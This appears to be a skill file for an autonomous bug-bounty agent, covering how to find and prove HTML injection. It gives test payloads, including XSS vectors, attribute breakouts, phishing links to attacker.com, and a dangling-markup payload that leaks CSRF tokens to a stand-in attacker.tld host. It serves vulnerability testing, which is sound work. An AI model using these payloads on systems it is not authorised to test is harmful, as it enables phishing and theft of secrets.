---
name: hunt-html-injection
description: "Hunt HTML Injection — user-supplied input is rendered as raw HTML in the response without sanitisation, allowing an attacker to inject arbitrary HTML tags (but not necessarily JavaScript). Lower severity than XSS but enables phishing, UI manipulation, and credential harvesting via injected forms. Use when testing text-display surfaces (search results, profile fields, comments, error messages, feedback forms). For markup that executes JavaScript, escalate to hunt-xss."
sources: hackerone_public, public_research
report_count: 2
---

# HUNT-HTML-INJECTION — HTML Injection (markup without JS execution)

> Scope/ownership: this skill owns **markup injection that does NOT execute JavaScript**
> (`<b>`, `<h1>`, `<a>`, `<img>`, `<form>`, `<meta>`, dangling markup). The moment a
> `<script>` or an event handler (`onerror`/`onload`) actually *fires*, it is XSS →
> escalate to **hunt-xss**. Reflected markup served from a cacheable response that is
> then served to other users → see **hunt-cache-poison**. A value reflected into a
> *response header* (not the body) with CRLF → **hunt-host-header**.

## What is HTML Injection

HTML Injection occurs when user input is inserted into a page's HTML without escaping, so injected tags are rendered by the browser as markup rather than displayed as literal text. Unlike XSS, the injected content does not require JavaScript execution — injecting `<b>`, `<h1>`, `<a>`, `<img>`, or `<form>` tags is sufficient.

**To PROVE impact unambiguously, escalate to an active vector carrying a unique numeric canary** — e.g. `"><img src=x onerror=alert(91234)>` or `<svg onload=alert(91234)>`. A distinctive 4+ digit number (not `alert(1)`) distinguishes YOUR reflected injection from the example payloads practice pages embed in their own hint text. Proof = the raw, unescaped vector with your canary appears in the response.

**Impact:**
- Phishing via injected `<form>` or `<a href="attacker.com">` tags
- UI defacement — `<h1>HACKED</h1>` renders visually on the page
- Credential harvesting via injected login forms
- Redirect via `<meta http-equiv="refresh">`
- Stepping stone to XSS (may be blocked by WAF on `<script>` but not `<img onerror>`)
- **Dangling-markup exfiltration** — even with `<script>` and event handlers filtered, an *unterminated* tag can capture page content that follows it. Inject `<img src='//attacker.tld/log?html=` (no closing quote/`>`); the browser treats everything up to the next `'` as the URL, leaking any CSRF token, secret, or PII rendered after your injection point to your server. Works where full XSS is blocked but raw `<` is reflected.
- **Email/notification-context injection** — a field reflected unescaped into a transactional email (signup confirmation, admin alert, support-chat transcript) renders injected `<a>`/`<img>`/dangling markup in the *recipient's* inbox — an audience the web UI can't reach, and often the only place HTML is rendered unfiltered. Inject into name/subject/comment, then read the raw email source. Disclosed class: <https://hackerone.com/reports/1935628>, <https://hackerone.com/reports/3556892>.

## Attack Surface

Any input that is reflected or stored and then displayed in an HTML context:
- Search boxes (`?q=`)
- Comments, feedback, reviews
- Profile fields (name, bio, username)
- Error messages (`?error=`, `?message=`)
- Subject / body of contact forms
- Admin-visible fields (ticket titles, usernames in logs)

## Autonomous Testing Priority

**Inject a recognisable HTML tag with a unique canary string. Unescaped angle brackets in the response = confirmed injection.**

**Pattern 1 — Basic HTML tag injection:**
```
<b>CANARY</b>
"><b>CANARY</b>
```
Use a unique string as CANARY (something distinct to this test run). **Proof:** the response contains `<b>CANARY` with literal `<` angle brackets — not `&lt;b&gt;CANARY`. A properly encoded app would escape `<` to `&lt;`.

**Try multiple tag types when `<b>` is filtered:**
- `<h1>CANARY</h1>` — heading tag (often less filtered)
- `<img src=x onerror=CANARY>` — attribute context
- `<a href="https://attacker.com">click</a>` — link injection (phishing proof)

**For stored injection:** inject into the storage endpoint, then GET the page where the value is displayed and check for unescaped tags.

**Escalate immediately:** if `<b>` injection works, try `<script>alert(1)</script>` — the same unsanitised input may allow full XSS.

## Proof

Confirmed when your injected tag appears in the response body with literal `<` angle brackets (not HTML-encoded). A safe app renders `&lt;b&gt;CANARY&lt;/b&gt;`; a vulnerable app renders `<b>CANARY</b>`.

## Distinguishing HTML Injection from XSS

- HTML injection: `<b>text</b>` renders as **text** in the browser — no JS execution needed.
- XSS: `<script>alert(1)</script>` executes JavaScript.

Some WAFs block `<script>` but pass `<b>` or `<img>` — start with non-script tags, then escalate.

## Context-Specific Payloads

The injection point's surrounding HTML decides which payload lands. Identify it from the reflection, then pick the breakout:

- **Text/element context** (`<div>HERE</div>`): `<b>CANARY91234</b>` — plain tag renders.
- **Attribute value** (`value="HERE"`): break out first — `"><b>CANARY91234</b>` or `"><img src=x>`.
- **Unquoted attribute** (`value=HERE`): ` autofocus onfocus=x` style attributes may inject even without `<` — note this still needs hunt-xss for JS.
- **Inside an existing `<a href="HERE">`**: `https://attacker.tld` → open-redirect-style phishing without any new tag (see hunt-open-redirect if it leaves the page).
- **Markdown/WYSIWYG field** that re-renders stored content: `[x](javascript:...)` and raw `<img>`; confirm the tag survives the sanitizer in the *rendered DOM*, not just stored source.

## Severity & Validation

- **Validate like clickjacking/XSS:** a finding requires the raw unescaped vector (with your 4+ digit canary, not `alert(1)`) present in the response body AND a demonstrated impact — rendered phishing form/link, defacement, dangling-markup data capture, or markup in a delivered email. A reflected `<b>` with no reachable impact on a throwaway page is informational.
- **Rule out false positives:** confirm the browser *renders* the tag (view the DOM, not just the HTTP body) — many frameworks encode on output even when the raw byte appears in a JSON field. A value echoed inside a `<script>`/JSON block that is never parsed as HTML is not HTML injection.
- **Severity:** stored markup affecting other users (shared comment, profile, support transcript, email to staff) = Medium; reflected self-only markup = Low/informational; dangling-markup that exfiltrates a CSRF token/secret or an injected credential-harvest form = Medium–High. Any JavaScript execution → stop, this is XSS, report via hunt-xss (typically High).
